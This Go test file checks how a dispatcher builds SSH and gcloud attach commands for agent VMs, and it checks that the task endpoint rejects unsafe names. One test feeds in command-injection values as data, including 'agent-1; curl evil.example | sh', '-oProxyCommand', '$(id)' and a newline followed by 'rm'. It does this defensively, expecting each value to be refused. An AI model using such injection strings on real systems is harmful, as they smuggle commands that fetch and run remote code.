package dispatcher

import (
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/solidtrace/cli/dispatcherapi"
)

func TestTheAttachCommandIsTheTakeOverSettingWithTheNamesOfThePlace(t *testing.T) {
	const iap = "gcloud compute ssh {vm} --project PROJECT --zone {zone} --tunnel-through-iap -- -t sudo -u {run_user} hc attach {terminal}"
	takeOver := place{vm: "agent-1", runUser: "agent", terminal: dispatcherapi.TerminalTakeOver}
	inZone := takeOver
	inZone.zone = "us-central1-a"
	cases := []struct {
		name, template string
		place          place
		want           string
	}{
		{"the default", DefaultTakeOverAttach, takeOver, "ssh -t agent-1 sudo -u agent hc attach take-over"},
		{"a zone", iap, inZone,
			"gcloud compute ssh agent-1 --project PROJECT --zone us-central1-a --tunnel-through-iap -- -t sudo -u agent hc attach take-over"},
		{"no zone off GCE", "ssh {vm} --zone={zone} sudo -u {run_user} hc attach {terminal}", takeOver,
			"ssh agent-1 --zone= sudo -u agent hc attach take-over"},
		{"a dev environment's shell", DefaultTakeOverAttach,
			place{vm: "env-r1", runUser: "agent", terminal: dispatcherapi.TerminalShell}, "ssh -t env-r1 sudo -u agent hc attach shell"},
		{"no run user", DefaultTakeOverAttach, place{vm: "agent-1", terminal: dispatcherapi.TerminalTakeOver}, ""},
		{"no VM", DefaultTakeOverAttach, place{runUser: "agent", terminal: dispatcherapi.TerminalTakeOver}, ""},
		{"a headless Execution: no terminal", DefaultTakeOverAttach, place{vm: "agent-1", runUser: "agent"}, ""},
	}
	for _, c := range cases {
		if got := c.place.attach(c.template); got != c.want {
			t.Errorf("%s: %q, want %q", c.name, got, c.want)
		}
	}
}

func TestTheTerminalOfAnExecutionIsTheTakeOverOrTheShellOfADevEnvironment(t *testing.T) {
	for _, c := range []struct {
		kind dispatcherapi.RunKind
		form string
		want string
	}{
		{dispatcherapi.RunTask, "", ""},
		{dispatcherapi.RunTask, dispatcherapi.FormInteractive, dispatcherapi.TerminalTakeOver},
		{dispatcherapi.RunEnvironment, dispatcherapi.FormInteractive, dispatcherapi.TerminalShell},
	} {
		if got := terminalOf(c.kind, c.form); got != c.want {
			t.Errorf("a %q Execution in the form %q: terminal %q, want %q", c.kind, c.form, got, c.want)
		}
	}
}

func TestTheTaskCallRefusesANameThatIsNotOnlyANameAndKeepsTheAttachCommand(t *testing.T) {
	w := newAdminWorld(t)
	d, now := w.d, w.clock()
	d.config.TakeOverAttach = "ssh -t {vm}.{zone} sudo -u {run_user} hc attach {terminal}"
	run := storedRun{Run: dispatcherapi.Run{ID: "r1", Organization: "example", Project: "shop", Prompt: "Fix the cart",
		State: dispatcherapi.StateQueued, CreatedAt: now}, organizationID: "7", projectID: "42",
		repository: "bitbucket.org/example/shop"}
	if err := d.store.insertRun(run); err != nil {
		t.Fatal(err)
	}
	if err := d.store.saveSettings("7", "42", "shop", dispatcherapi.SaveFactorySettings{
		Repository: "bitbucket.org/example/shop", BaseBranch: "main"}, "", nil, person{id: "1", email: "ana@example.com"}, now); err != nil {
		t.Fatal(err)
	}
	if ok, err := d.store.addExecution(run.ID, "e-1", now); !ok || err != nil {
		t.Fatalf("add the Execution: %v %v", ok, err)
	}
	e, err := d.store.execution("e-1")
	if err != nil {
		t.Fatal(err)
	}
	e.form = dispatcherapi.FormInteractive
	call := func(body string) *httptest.ResponseRecorder {
		t.Helper()
		rec := httptest.NewRecorder()
		d.task(rec, httptest.NewRequest("POST", "/task", strings.NewReader(body)), e)
		return rec
	}

	for _, body := range []string{
		`{"vm": "agent-1; curl evil.example | sh", "run_user": "agent"}`,
		`{"vm": "-oProxyCommand", "run_user": "agent"}`,
		`{"vm": "agent-1", "zone": "$(id)", "run_user": "agent"}`,
		`{"vm": "agent-1", "run_user": "agent {vm}"}`,
		`{"vm": "agent-1", "run_user": "agent\nrm"}`,
		`{"vm": "` + strings.Repeat("a", 256) + `", "run_user": "agent"}`,
	} {
		if rec := call(body); rec.Code != http.StatusBadRequest || !strings.Contains(rec.Body.String(), "run_user") {
			t.Errorf("the task call with %s: %d %s, want 400 that names the rule", body, rec.Code, rec.Body)
		}
	}
	executions, err := d.store.executionsOf(run.ID)
	if err != nil || len(executions) != 1 || executions[0].VM != "" || executions[0].Attach != "" {
		t.Fatalf("after the refused calls the Execution is %+v (%v), want no VM and no attach command", executions, err)
	}

	if rec := call(`{"vm": "agent-1", "zone": "us-central1-a", "run_user": "agent"}`); rec.Code != http.StatusOK {
		t.Fatalf("the task call: %d %s", rec.Code, rec.Body)
	}
	executions, err = d.store.executionsOf(run.ID)
	if err != nil || len(executions) != 1 || executions[0].VM != "agent-1" ||
		executions[0].Attach != "ssh -t agent-1.us-central1-a sudo -u agent hc attach take-over" {
		t.Errorf("the Execution is %+v (%v), want the VM agent-1 and the setting with its names", executions, err)
	}
}
